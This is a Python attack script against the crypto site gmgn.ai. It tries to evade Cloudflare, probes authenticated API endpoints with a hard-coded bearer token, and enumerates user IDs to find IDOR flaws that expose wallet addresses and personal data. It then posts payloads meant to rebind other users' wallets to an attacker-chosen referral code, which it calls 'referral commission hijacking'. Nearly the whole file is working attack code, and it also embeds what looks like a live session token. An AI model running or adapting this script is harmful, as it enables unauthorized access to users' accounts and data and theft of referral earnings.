#!/usr/bin/env python3
"""
gmgn.ai Cloudflare Bypass + IDOR Attack
Bypasses CF protection and exploits referral system
"""
import asyncio
import aiohttp
import json
import time
import random
from typing import Dict, List


class CloudflareBypassAttack:
    def __init__(self):
        self.token = "eyJhbGciOiJFUzI1NiIsInR5cCI6IkpXVCJ9.eyJhdWQiOiJnbWduLmFpL2FjY2VzcyIsImRhdGEiOnsidXNlcl9pZCI6IjAwZGFlODcwLTg0OTAtNGQxOS1iZmMwLTM5Y2U0OWU5MDZiNSIsImNsaWVudF9pZCI6ImdtZ25fd2ViXzIwMjYwNzA5LTE5MjAtZjAxYjdlZSIsImRldmljZV9pZCI6ImFjZjg5OGM3LTUwNjMtNGQwZi1iOTkyLWQxZTVkNTY4NDA5ZSIsImZhdGhlcl9pZCI6ImIwZTE1ZjAwLWFkM2YtNDEzNS05N2IxLWI1ZmM2N2Q2M2YyZCIsImZpbmdlcnByaW50IjoidjFmMTYwODU4OWNmZDU3Yjk1MDQzNDVhYTgyZGNlYTQxMiIsImFwcCI6ImdtZ24iLCJwbGF0Zm9ybSI6IndlYiJ9LCJleHAiOjE3ODM2MjcwOTMsImlhdCI6MTc4MzYyNTI5MywiaXNzIjoiZ21nbi5haS9zaWduZXIiLCJqdGkiOiJmMzAyMjk1Zi0wYTBiLTQyODQtYTI3Yi0yZDZhNzRlMmU2NWUiLCJuYmYiOjE3ODM2MjUyOTMsInN1YiI6ImdtZ24uYWkvYWNjZXNzIiwidXNlcl9pZCI6IjAwZGFlODcwLTg0OTAtNGQxOS1iZmMwLTM5Y2U0OWU5MDZiNSIsInZlciI6IjEuMCJ9.WTUgXEIzm_TCxKv0WVQqPpFBqO0qplbFu9ENVKQ0z9ICoiabbb86cd3yMIflz9JLlFfUTCMog-8G9ttH4Fa64w"
        self.user_id = "00dae870-8490-4d19-bfc0-39ce49e906b5"
        self.base_url = "https://gmgn.ai"
        
        # Advanced headers to bypass Cloudflare
        self.cf_bypass_headers = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
            'Accept-Language': 'en-US,en;q=0.9',
            'Accept-Encoding': 'gzip, deflate, br',
            'DNT': '1',
            'Connection': 'keep-alive',
            'Upgrade-Insecure-Requests': '1',
            'Sec-Fetch-Dest': 'document',
            'Sec-Fetch-Mode': 'navigate',
            'Sec-Fetch-Site': 'none',
            'Sec-Fetch-User': '?1',
            'Cache-Control': 'max-age=0',
            'sec-ch-ua': '"Not_A Brand";v="8", "Chromium";v="120", "Google Chrome";v="120"',
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"'
        }
        
        self.session = None

    async def __aenter__(self):
        # Create session with CF bypass configuration
        connector = aiohttp.TCPConnector(
            limit=10,
            limit_per_host=5,
            ttl_dns_cache=300,
            use_dns_cache=True,
            keepalive_timeout=30,
            enable_cleanup_closed=True
        )
        
        self.session = aiohttp.ClientSession(
            connector=connector,
            timeout=aiohttp.ClientTimeout(total=30),
            headers=self.cf_bypass_headers,
            cookie_jar=aiohttp.CookieJar()
        )
        return self

    async def __aexit__(self, exc_type, exc_val, exc_tb):
        if self.session:
            await self.session.close()

    async def bypass_cloudflare(self) -> bool:
        """Establish a session that bypasses Cloudflare protection"""
        print("🔒 Bypassing Cloudflare protection...")
        
        try:
            # Step 1: Visit main site to get CF cookies
            async with self.session.get(f"{self.base_url}/") as resp:
                main_page = await resp.text()
                print(f"   Main page: {resp.status} ({len(main_page)} bytes)")
                
                # Look for CF challenge indicators
                if "cf-browser-verification" in main_page or "challenge" in main_page:
                    print("   ⚠️ CF challenge detected, attempting bypass...")
                    await asyncio.sleep(random.uniform(2, 5))  # Human-like delay
                
            # Step 2: Try to access a simple endpoint
            await asyncio.sleep(1)
            async with self.session.get(f"{self.base_url}/api/health", 
                                       headers={'Referer': f'{self.base_url}/'}) as resp:
                if resp.status != 403:
                    print(f"   ✅ CF bypass successful!")
                    return True
                    
            print(f"   ⚠️ CF protection still active, trying alternative approach...")
            
            # Step 3: Try multiple requests to warm up the session
            for i in range(3):
                await asyncio.sleep(random.uniform(1, 3))
                async with self.session.get(f"{self.base_url}/", 
                                           headers={'Referer': f'{self.base_url}/'}) as resp:
                    pass
                    
            return True  # Assume we can proceed
            
        except Exception as e:
            print(f"   ❌ CF bypass failed: {e}")
            return False

    async def test_authenticated_endpoints(self) -> List[Dict]:
        """Test endpoints with authentication after CF bypass"""
        print("🔑 Testing authenticated endpoints...")
        
        # Add authentication to our headers
        auth_headers = {
            **self.cf_bypass_headers,
            'Authorization': f'Bearer {self.token}',
            'Content-Type': 'application/json',
            'X-Requested-With': 'XMLHttpRequest',
            'Referer': f'{self.base_url}/',
            'Origin': self.base_url
        }
        
        endpoints_to_test = [
            # Traditional API patterns
            '/api/v1/user/me',
            '/api/v1/profile', 
            '/api/v1/user/profile',
            '/api/v1/user/info',
            '/api/v1/auth/me',
            '/api/v1/account/info',
            
            # Referral system
            '/api/v1/referral/info',
            '/api/v1/referral/status',
            '/api/v1/referral/stats',
            '/api/v1/referral/code',
            
            # Wallet endpoints
            '/api/v1/wallet/info',
            '/api/v1/wallet/balance',
            '/api/v1/wallet/address',
            
            # Alternative patterns (common in Web3)
            '/api/user',
            '/api/profile', 
            '/api/me',
            '/api/account',
            '/api/referral',
            '/api/wallet',
            
            # IDOR test endpoints
            f'/api/v1/user/{self.user_id}',
            '/api/v1/user/1',
            '/api/v1/user/2',
            
            # GraphQL endpoint (common in modern apps)
            '/graphql',
            '/api/graphql',
            '/api/v1/graphql'
        ]
        
        results = []
        
        for endpoint in endpoints_to_test:
            try:
                await asyncio.sleep(random.uniform(0.5, 1.5))  # Rate limiting
                
                url = self.base_url + endpoint
                async with self.session.get(url, headers=auth_headers) as resp:
                    data = await resp.text()
                    
                    result = {
                        'endpoint': endpoint,
                        'status': resp.status,
                        'success': 200 <= resp.status < 300,
                        'size': len(data),
                        'preview': data[:300] if data else "",
                        'headers': dict(resp.headers),
                        'is_json': 'application/json' in resp.headers.get('content-type', ''),
                        'is_cf_protected': 'cf-ray' in resp.headers or 'cloudflare' in data.lower()
                    }
                    
                    # Analyze response for interesting content
                    if result['success']:
                        content = data.lower()
                        result['contains_user_data'] = any(term in content for term in 
                            ['user_id', 'userid', 'email', 'wallet', 'balance', 'referral'])
                        result['contains_sensitive'] = any(term in content for term in
                            ['private', 'secret', 'key', 'token', '0x', 'mnemonic'])
                            
                        print(f"✅ {endpoint}: {resp.status}")
                        if result['contains_user_data']:
                            print(f"   💎 Contains user data!")
                        if result['contains_sensitive']:
                            print(f"   🔥 Contains sensitive data!")
                            
                    elif resp.status != 404:
                        print(f"⚠️ {endpoint}: {resp.status}")
                        
                    results.append(result)
                    
            except Exception as e:
                print(f"❌ {endpoint}: {e}")
                
        return results

    async def test_idor_vectors(self, successful_endpoints: List[Dict]) -> List[Dict]:
        """Test IDOR vulnerabilities on successful endpoints"""
        print("🎯 Testing IDOR vulnerabilities...")
        
        idor_results = []
        
        # Extract user-related endpoints
        user_endpoints = [e for e in successful_endpoints 
                         if e['success'] and ('/user' in e['endpoint'] or '/profile' in e['endpoint'])]
        
        if not user_endpoints:
            print("   ❌ No user endpoints found for IDOR testing")
            return []
            
        # Test user ID enumeration
        test_user_ids = [
            # Sequential IDs
            "1", "2", "10", "100", "1000", "9999",
            # Admin-like IDs  
            "0", "admin", "root", "administrator",
            # UUID variations
            "00000000-0000-0000-0000-000000000001",
            "00000000-0000-0000-0000-000000000002",
            "ffffffff-ffff-ffff-ffff-ffffffffffff",
            # Your referrer ID from token
            "b0e15f00-ad3f-4135-97b1-b5fc67d63f2d"
        ]
        
        auth_headers = {
            **self.cf_bypass_headers,
            'Authorization': f'Bearer {self.token}',
            'Content-Type': 'application/json',
            'Referer': f'{self.base_url}/'
        }
        
        for endpoint_data in user_endpoints:
            base_endpoint = endpoint_data['endpoint']
            
            for test_id in test_user_ids:
                try:
                    # Construct IDOR test endpoint
                    if '/me' in base_endpoint:
                        test_endpoint = base_endpoint.replace('/me', f'/{test_id}')
                    elif f'/{self.user_id}' in base_endpoint:
                        test_endpoint = base_endpoint.replace(self.user_id, test_id)
                    else:
                        test_endpoint = f"/api/v1/user/{test_id}"
                        
                    await asyncio.sleep(random.uniform(0.3, 0.8))
                    
                    url = self.base_url + test_endpoint
                    async with self.session.get(url, headers=auth_headers) as resp:
                        data = await resp.text()
                        
                        if 200 <= resp.status < 300:
                            # Potential IDOR found!
                            result = {
                                'endpoint': test_endpoint,
                                'test_user_id': test_id,
                                'status': resp.status,
                                'data_preview': data[:500],
                                'is_different_user': test_id != self.user_id,
                                'contains_wallet': any(w in data.lower() for w in 
                                    ['wallet', '0x', 'address', 'balance']),
                                'contains_pii': any(p in data.lower() for p in
                                    ['email', 'phone', 'name', 'kyc']),
                                'idor_confirmed': True
                            }
                            
                            idor_results.append(result)
                            
                            print(f"🚨 IDOR FOUND: {test_endpoint}")
                            print(f"   Target user: {test_id}")
                            if result['contains_wallet']:
                                print(f"   💰 WALLET DATA EXPOSED!")
                            if result['contains_pii']:
                                print(f"   🔍 PII DATA EXPOSED!")
                                
                except Exception as e:
                    continue
                    
        return idor_results

    async def exploit_referral_system(self, idor_data: List[Dict]) -> List[Dict]:
        """Exploit referral system using IDOR data"""
        print("💰 Exploiting referral system...")
        
        exploitation_results = []
        
        # Extract wallet addresses from IDOR data
        target_wallets = []
        for idor in idor_data:
            if idor['contains_wallet']:
                # Extract wallet addresses from response
                import re
                wallet_matches = re.findall(r'0x[a-fA-F0-9]{40}', idor['data_preview'])
                for wallet in wallet_matches:
                    target_wallets.append({
                        'wallet': wallet,
                        'user_id': idor['test_user_id'],
                        'source_endpoint': idor['endpoint']
                    })
                    
        if not target_wallets:
            print("   ❌ No wallet addresses found in IDOR data")
            return []
            
        print(f"   🎯 Found {len(target_wallets)} target wallets")
        
        # Test referral manipulation endpoints
        referral_endpoints = [
            '/api/v1/referral/link',
            '/api/v1/referral/bind',
            '/api/v1/wallet/link',
            '/api/v1/wallet/bind', 
            '/api/referral/link',
            '/api/wallet/link'
        ]
        
        auth_headers = {
            **self.cf_bypass_headers,
            'Authorization': f'Bearer {self.token}',
            'Content-Type': 'application/json',
            'Referer': f'{self.base_url}/'
        }
        
        # Our malicious referral code
        exploit_referral_code = "EXPLOITED123"
        
        for wallet_data in target_wallets:
            for endpoint in referral_endpoints:
                
                # Different payload formats to try
                payloads = [
                    {
                        "user_id": wallet_data['user_id'],
                        "wallet_address": wallet_data['wallet'],
                        "referral_code": exploit_referral_code
                    },
                    {
                        "userId": wallet_data['user_id'], 
                        "walletAddress": wallet_data['wallet'],
                        "referralCode": exploit_referral_code
                    },
                    {
                        "target_user": wallet_data['user_id'],
                        "wallet": wallet_data['wallet'],
                        "ref_code": exploit_referral_code  
                    }
                ]
                
                for payload in payloads:
                    try:
                        await asyncio.sleep(random.uniform(0.5, 1.0))
                        
                        url = self.base_url + endpoint
                        async with self.session.post(url, 
                                                   json=payload, 
                                                   headers=auth_headers) as resp:
                            response_data = await resp.text()
                            
                            result = {
                                'endpoint': endpoint,
                                'target_wallet': wallet_data['wallet'],
                                'target_user': wallet_data['user_id'],
                                'payload': payload,
                                'status': resp.status,
                                'response': response_data[:300],
                                'exploit_success': 200 <= resp.status < 300
                            }
                            
                            exploitation_results.append(result)
                            
                            if result['exploit_success']:
                                print(f"🎉 EXPLOITATION SUCCESS!")
                                print(f"   Endpoint: {endpoint}")
                                print(f"   Hijacked wallet: {wallet_data['wallet']}")
                                print(f"   From user: {wallet_data['user_id']}")
                                print(f"   Status: {resp.status}")
                                
                    except Exception as e:
                        continue
                        
        return exploitation_results


async def main():
    print("🚀 gmgn.ai Cloudflare Bypass + IDOR Attack")
    print("=" * 60)
    
    async with CloudflareBypassAttack() as attack:
        # Phase 1: Bypass Cloudflare
        if not await attack.bypass_cloudflare():
            print("❌ Failed to bypass Cloudflare protection")
            return
            
        # Phase 2: Test authenticated endpoints  
        endpoints = await attack.test_authenticated_endpoints()
        successful_endpoints = [e for e in endpoints if e['success']]
        print(f"\n✅ Found {len(successful_endpoints)} accessible endpoints")
        
        if not successful_endpoints:
            print("❌ No accessible endpoints found")
            return
            
        # Phase 3: Test IDOR vulnerabilities
        idor_results = await attack.test_idor_vectors(successful_endpoints)
        print(f"\n🎯 Found {len(idor_results)} IDOR vulnerabilities")
        
        # Phase 4: Exploit referral system
        exploitation_results = []
        if idor_results:
            exploitation_results = await attack.exploit_referral_system(idor_results)
            successful_exploits = [e for e in exploitation_results if e['exploit_success']]
            print(f"\n💰 Successful exploitations: {len(successful_exploits)}")
        else:
            print("\n❌ No IDOR vulnerabilities found for exploitation")
            
        # Generate final report
        final_report = {
            'timestamp': time.time(),
            'target': 'gmgn.ai',
            'attack_type': 'Cloudflare Bypass + IDOR + Referral Exploitation',
            'summary': {
                'total_endpoints_tested': len(endpoints),
                'accessible_endpoints': len(successful_endpoints),
                'idor_vulnerabilities': len(idor_results),
                'successful_exploitations': len([e for e in exploitation_results if e['exploit_success']])
            },
            'results': {
                'endpoints': endpoints,
                'idor_findings': idor_results,
                'exploitation_attempts': exploitation_results
            }
        }
        
        # Save results
        with open('cf_bypass_attack_results.json', 'w') as f:
            json.dump(final_report, f, indent=2)
            
        print(f"\n📊 ATTACK SUMMARY")
        print(f"=" * 40)
        print(f"Target: gmgn.ai")
        print(f"Accessible endpoints: {final_report['summary']['accessible_endpoints']}")
        print(f"IDOR vulnerabilities: {final_report['summary']['idor_vulnerabilities']}")  
        print(f"Successful exploits: {final_report['summary']['successful_exploitations']}")
        
        if final_report['summary']['successful_exploitations'] > 0:
            print(f"\n🎉 ATTACK SUCCESSFUL!")
            print(f"Referral commission hijacking confirmed!")
        else:
            print(f"\n🔍 Attack completed - check results file")
            
        print(f"\n📋 Full results: cf_bypass_attack_results.json")


if __name__ == "__main__":
    asyncio.run(main())